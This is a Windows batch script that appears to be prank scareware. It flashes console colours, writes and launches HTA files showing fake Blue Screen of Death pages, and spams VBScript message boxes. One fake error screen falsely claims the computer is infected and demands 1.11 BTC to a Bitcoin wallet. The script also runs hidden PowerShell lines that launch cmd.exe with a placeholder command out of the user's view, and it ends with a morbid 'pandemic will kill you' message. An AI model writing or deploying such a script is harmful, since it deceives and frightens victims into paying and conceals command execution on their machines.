@echo off
setlocal enabledelayedexpansion

set "hex=0123456789abcdef"

for /L %%i in (1, 1, 10) do (
    set /a "rand1=!RANDOM! * 16 / 32768"
    set /a "rand2=!RANDOM! * 16 / 32768"
    
    if "!rand1!"=="!rand2!" set /a "rand2=(!rand2! + 1) % 16"

    for %%a in (!rand1!) do for %%b in (!rand2!) do (
        set "c1=!hex:~%%a,1!"
        set "c2=!hex:~%%b,1!"
        color !c1!!c2!
    )

    pathping 127.0.0.1 -n -q 1 -p 10 > nul
    cls

    :: Generate random number of columns (1 to 100)
    set /a "cols=!RANDOM! * 100 / 32768 + 1"
    :: Generate random number of rows/lines (1 to 100)
    set /a "rows=!RANDOM! * 100 / 32768 + 1"

    :: Build a single line with random columns of "OwO"
    set "line="
    for /L %%j in (1, 1, !cols!) do set "line=!line!OwO "

    :: Print that line for the random number of rows
    for /L %%j in (1, 1, !rows!) do echo !line!
)

color 07
endlocal
powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -ArgumentList '/c your_command' -WindowStyle Hidden"
(
echo ^<html^>^<head^>^<title^>Microsoft Windows^</title^> 
echo. 
echo ^<hta:application id="oBVC" 
echo applicationname="BSOD"  
echo version="1.0" 
echo maximizebutton="no" 
echo minimizebutton="no" 
echo Caption="no" 
echo windowstate="maximize"/^> 
echo. 
echo ^</head^>^<body bgcolor="#be00a5" scroll="no"^> 
echo ^<font face="Lucida Console" size="4" color="white"^> 
echo ^<p^>A problem has been detected and windows has been shutdown to prevent damage to your computer.^</p^> 
echo. 
echo ^<p^>I_NEED_HUGS_OWO^</p^> 
echo. 
echo ^<p^>If this is the first time you've seen this stop error screen, restart your computer, If this screen appears again, follow these steps:^</p^> 
echo. 
echo ^<p^>Check to make sure any new hardware or software is properly installed. If this is a new installation, ask your hardware or software manufacturer for any windows updates you might need.^</p^> 
echo. 
echo ^<p^>If problems continue, disable or remove any newly installed hardware or software. Disable BIOS memory options such as caching or shadowing. If you need to use Safe Mode to remove or disable components, restart your computer, press F8 to select Advanced Startup Options, and then select Safe Mode.^</p^> 
echo. 
echo ^<p^>Technical information:^</p^> 
echo. 
echo ^<p^>*** STOP: 0x6969 ^(0x6961,0x002,0xFF,0x190F1B44^)^</p^> 
echo. 
echo. 
echo ^<p^>***  owo.sys - Address F86B5A89 base at F86B5000, DateStamp 3dd9919eb^</p^> 
echo. 
echo ^<p^>Beginning dump of physical memory^</p^> 
echo ^<p^>Physical memory dump complete.^</p^> 
echo ^<p^>Contact your system administrator or technical support group for further assistance.^</p^> 
echo.
echo. 
echo ^</font^> 
echo ^</body^>
echo.
echo ^<script language="javascript"^>
echo function noClick^(^) {
echo if ^(^(event.button==1^)^|^|^(event.button==2^)^) {
echo alert^('OWO'^)
echo }
echo }
echo document.onmousedown=noClick
echo ^</script^>
echo.  
echo ^</html^> 
) > owo.hta 

echo Randomize : MsgBox "OWO OWO OWO OWO OWO", Split("0,1,2,3,4,5,16,32,48,64,17,18,19,33,34,35,49,50,51,65", ",")(Int(20 * Rnd)), "OWO OWO OWO OWO OWO" > owo.vbs

start owo.hta
start owo.vbs
powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -ArgumentList '/c your_command' -WindowStyle Hidden"

del /f /q "owo.hta" > nul
start owo.vbs
start owo.vbs
powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -ArgumentList '/c your_command' -WindowStyle Hidden"
title PANDEMIC WARNING
start owo.vbs
start owo.vbs
start owo.vbs
(
echo ^<html^>^<head^>^<title^>Microsoft Windows^</title^> 
echo. 
echo ^<hta:application id="oBVC" 
echo applicationname="BSOD"  
echo version="1.0" 
echo maximizebutton="no" 
echo minimizebutton="no" 
echo Caption="no" 
echo windowstate="maximize"/^> 
echo. 
echo ^</head^>^<body bgcolor="#ff0000" scroll="no"^> 
echo ^<font face="Lucida Console" size="4" color="white"^> 
echo ^<p^>YOUR COMPUTER HAS BEEN INFECTED BY YOUCEF ATAL HORROR NANO OWO UWU UB 2017 STINGRAY AND MORE^</p^> 
echo. 
echo ^<p^>1_CMD_LINE_ONLY^</p^> 
echo. 
echo ^<p^>YOU HAVE NO CHOICE BUT TO CALL A TECHNITIAN TO REMOVE ME^</p^> 
echo. 
echo ^<p^>WHILE YOU DO THAT REMOVE ALL PARTS OF YOUR COMPUTER THAT IS INFECTED AND MIGHT AS WELL IF THE MOTHERBOARD IS INFECTED BUY A NEW ONE^</p^> 
echo. 
echo ^<p^>GENUINE HOW DID YOU FUCK THIS UP WITH ONLY A COMMAND LINE, I HAVE NO TIME TO AWNSER, JUST PAY ME 1.11 BTC IN MY WALLET bc1qflynnxzsnxmsuk3fyd4cdj7k75m9tfny48z4a5^</p^> 
echo. 
echo ^<p^>ERROR CODE:^</p^> 
echo. 
echo ^<p^>*** STOP: 0x666 ^(0x777,0x000,0x999,0xUB^)^</p^> 
echo. 
echo. 
echo ^<p^>***  cmd.exe - Address UBUBUB base at 999, DateStamp ATAL^</p^> 
echo. 
echo ^</font^> 
echo ^</body^>
echo.
echo ^<script language="javascript"^>
echo function noClick^(^) {
echo if ^(^(event.button==1^)^|^|^(event.button==2^)^) {
echo alert^('LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA LALALAA'^)
echo }
echo }
echo document.onmousedown=noClick
echo ^</script^>
echo.  
echo ^</html^> 
) > aaa.hta 
start aaa.hta
start owo.vbs
start owo.vbs
start owo.vbs
start owo.vbs
del /f /q "aaa.hta" > nul
start owo.vbs
start owo.vbs
start owo.vbs
(
echo ^<html^>^<head^>^<title^>Microsoft Windows^</title^> 
echo. 
echo ^<hta:application id="oBVC" 
echo applicationname="BSOD"  
echo version="1.0" 
echo maximizebutton="no" 
echo minimizebutton="no" 
echo Caption="no" 
echo windowstate="maximize"/^> 
echo. 
echo ^</head^>^<body bgcolor="#cfcfcf" scroll="no"^> 
echo ^<font face="Lucida Console" size="4" color="white"^> 
echo ^<p^>GET EGGED ON^</p^> 
echo. 
echo ^<p^>EGG_EGG_EGG^</p^> 
echo. 
echo ^<p^>GET EGGED ON^</p^> 
echo. 
echo ^<p^>GET EGGED ON^</p^> 
echo. 
echo ^<p^>GET EGGED ON^</p^> 
echo. 
echo ^<p^>EGG CODE:^</p^> 
echo. 
echo ^<p^>*** STOP: GET EGGED ON^</p^> 
echo. 
echo. 
echo ^<p^>***  egg.sys - Address GET_EGG_ON base at EGG, DateStamp EGG^</p^> 
echo. 
echo ^</font^> 
echo ^</body^>
echo.
echo ^<script language="javascript"^>
echo function noClick^(^) {
echo if ^(^(event.button==1^)^|^|^(event.button==2^)^) {
echo alert^('GET EGGED ON'^)
echo }
echo }
echo document.onmousedown=noClick
echo ^</script^>
echo.  
echo ^</html^> 
) > egg.hta 
start egg.hta
start owo.vbs
start owo.vbs
start owo.vbs
start owo.vbs
del /f /q "egg.hta" > nul
start owo.vbs
start owo.vbs
start owo.vbs
color 17 & cls & echo: & echo Life is like metal & echo it starts off neutral & echo but slowly rots & echo: & echo there are no feelings & echo you start to loose them & echo you will always smile & echo: & echo the pandemic will kill you & echo and ~99.998%% of people won't survive & echo: & echo you will always be buried even & echo when you're not dead at any & echo time soon & echo: & echo you force the jaw to make your & echo mouth go wide and go up & echo only to be stuck in this place & echo for years and years & echo: & prompt Last Wish: 
start owo.vbs
start owo.vbs
start owo.vbs
start owo.vbs
del /f /q "owo.vbs" > nul
